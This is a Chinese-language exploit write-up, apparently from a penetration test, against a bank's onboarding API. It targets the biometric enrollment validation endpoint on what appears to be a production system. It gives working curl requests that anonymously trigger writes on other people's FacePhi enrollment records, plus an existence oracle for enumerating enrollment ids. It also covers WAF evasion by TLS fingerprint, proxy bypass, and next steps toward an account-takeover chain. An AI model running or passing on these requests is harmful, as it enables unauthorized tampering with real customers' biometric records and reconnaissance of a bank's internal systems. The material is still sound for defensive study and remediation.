# onboarding 生物识别 enrolamiento validacion：匿名未授权写 + 存在性 oracle

## 结论一句话

`POST /onboarding/api/v1.0/biometria/{id_persona}/enrolamientos/{id_enrolamiento}/validacion`
是 onboarding BFF 里一个**写型**端点，但：

- 不校验 `session-id` 是否有效（任意字符串/从未初始化的随机 UUID 均可）
- 不校验路径 `id_persona` 是否等于会话 persona（`X-Id-Persona` 任意）
- 不校验 `id_enrolamiento` 是否属于本会话
- 请求体为空，`Content-Type` 不必填

只要知道一个**已存在的** FacePhi enrolamiento 数字 id，就能让 BFF 全链路去上游
GET enrolamiento 并触发验证，返回 `201`。不存在的 id 返回 `500` 并原样回显内部上游
`api.gscorp.ad` 的 404 文案 → 存在性 oracle + 内部主机/Feign 客户端类名泄露。

**影响边界**：该验证不会置位本会话的生物门；随后 `POST /aceptacion/{id_persona}` 仍
`403 BIOMETRIA_NO_VALIDADA`。所以单独**不构成**自助开户绕过，属于
「对第三方生物登记记录的未授权操作（完整性）」+「id 枚举面」。

## 前置条件

1. onboarding BFF 可达：`/onboarding/api/v1.0/`，前置可能有 F5 BIG-IP ASM。
2. 无需账号 / Cookie / token / 短信 / 邮箱。
3. 本机有代理时 curl 必须 `--noproxy '*'`，否则会拿到代理页造成假 200。
   F5 会按 TLS 指纹重置 python/urllib：**发请用 curl，Python 只做本地加解密**。
4. 限速 ≥3s/请求；这端点有写副作用，真实记录不要连发。
5. 需要一个已存在的 enrolamiento 数字 id（实测 `id=1` 命中；可用下面的 oracle 判存在性）。

## 请求 1：匿名触发验证（会返回 201）

```bash
curl -sS --noproxy '*' -i -X POST \
  'https://<HOST>/onboarding/api/v1.0/biometria/<ID_PERSONA>/enrolamientos/1/validacion' \
  -H 'session-id: 00000000-0000-4000-8000-000000000000' \
  -H 'X-Id-Persona: <ID_PERSONA>' \
  -H 'Accept: application/json' \
  --data ''
```

说明：

- `session-id` 填**任意** UUID（甚至从未调过 `consulta-oferta` 的随机值）即可；
  该头是必需字段（缺失 → `400`/0B），但内容不校验。
- body 为空（`Content-Length: 0`）。
- 路径里的 `<ID_PERSONA>` 改成另一个 persona 同样成功（无 persona 绑定）。

判据回显（应用层，不是 9819B 的 F5 拦截页）：

```
HTTP/1.1 201
Content-Length: 0
X-Correlation-Id: <uuid>
```

## 请求 2：enrolamiento 存在性 oracle（只读，优先用这个枚举）

```bash
curl -sS --noproxy '*' -i -X POST \
  'https://<HOST>/onboarding/api/v1.0/biometria/<ID_PERSONA>/enrolamientos/999999999/validacion' \
  -H 'session-id: 00000000-0000-4000-8000-000000000000' \
  -H 'X-Id-Persona: <ID_PERSONA>' \
  --data ''
```

回显：

```
HTTP/1.1 500
{"estado":"Internal Server Error","codigo":500,"tipo":"TECNICO",
 "detalle":"[404 ] during [GET] to
 [https://api.gscorp.ad/supervielle/prod/api-biometria-facephi/v1.0/enrolamientos/999999999]
 [BiometriaFacePhiClient#getEnrolamiento(long)]:
 [{\"estado\":\"Not Found\",\"codigo\":\"404\",\"tipo\":\"negocio\",
   \"detalle\":\"No se encontró enrolamiento con el id espeficado\" ...}]"}
```

判定：

- `201` / 0B → enrolamiento id 存在（并且已被触发验证，有写副作用）
- `500` + 上游 404 文案 → 不存在（只读，无副作用）
- `500` + `'id' debe ser mayor que '0', pero es '0'.` → id 非法（0/负数）

## 请求 3：边界确认（判断能否升级为开户绕过）

紧接请求 1 之后投合规的 `datos_personales`（33 项 AES 信封）：

```
POST /onboarding/api/v1.0/aceptacion/<ID_PERSONA>   → 403
{"codigo":403,"tipo":"NEGOCIO","detalle":"BIOMETRIA_NO_VALIDADA",
 "errores":[{"detalle":"La sesión no cuenta con una validación biométrica válida para la persona indicada."}]}
```

即：验证的是**别人**的 enrolamiento，本会话生物门未被置位 → 不能据此完成开户。

## 常见失败原因

| 现象 | 原因 |
|---|---|
| 9819B HTML「Solicitud Rechazada」 | 被 F5 拦（URL×方法），不是接口不存在 |
| 400 / 0B | 缺 `session-id` 头（内容随意但头必须存在） |
| 拿到代理页/假 200 | 未加 `--noproxy '*'` |
| 500 `'id' debe ser mayor que '0'` | enrolamiento id 传了 0/负数 |

## 后续利用方向（未验证）

同一锚点可先对他人 enrolamiento 调 `validacion`，再经
`GET /onboarding/api/v1.0/personas/{id_persona}`（会话↔persona 无绑定）惰性改绑会话，
验证 enrolamiento → persona 映射关系后评估接管链。枚举请优先用请求 2 的只读 oracle，
并对真实记录限速、少量抽验。

## 证伪条件

对同一已存在 enrolamiento id 的 validacion 返回非 201（403/404/500），或路径 persona /
会话 persona 不匹配时被拒（400/403），或不存在 id 不再回显上游 404 —— 则本结论作废。